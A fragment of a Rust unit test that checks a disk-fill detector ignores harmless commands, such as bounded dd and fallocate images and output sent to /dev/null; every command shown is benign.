        // Legitimate bounded images, piped yes, and /dev/null sinks must NOT trigger
        assert!(detect_unbounded_disk_fill("dd if=/dev/zero of=test.img bs=1M count=10").is_none());
        assert!(detect_unbounded_disk_fill("dd if=/dev/zero of=/dev/null bs=1M").is_none());
        assert!(detect_unbounded_disk_fill("yes | ./installer.sh > /tmp/install.log").is_none());
        assert!(detect_unbounded_disk_fill("cat /dev/zero > /dev/null").is_none());
        assert!(detect_unbounded_disk_fill("fallocate -l 64M test.img").is_none());
    }
}
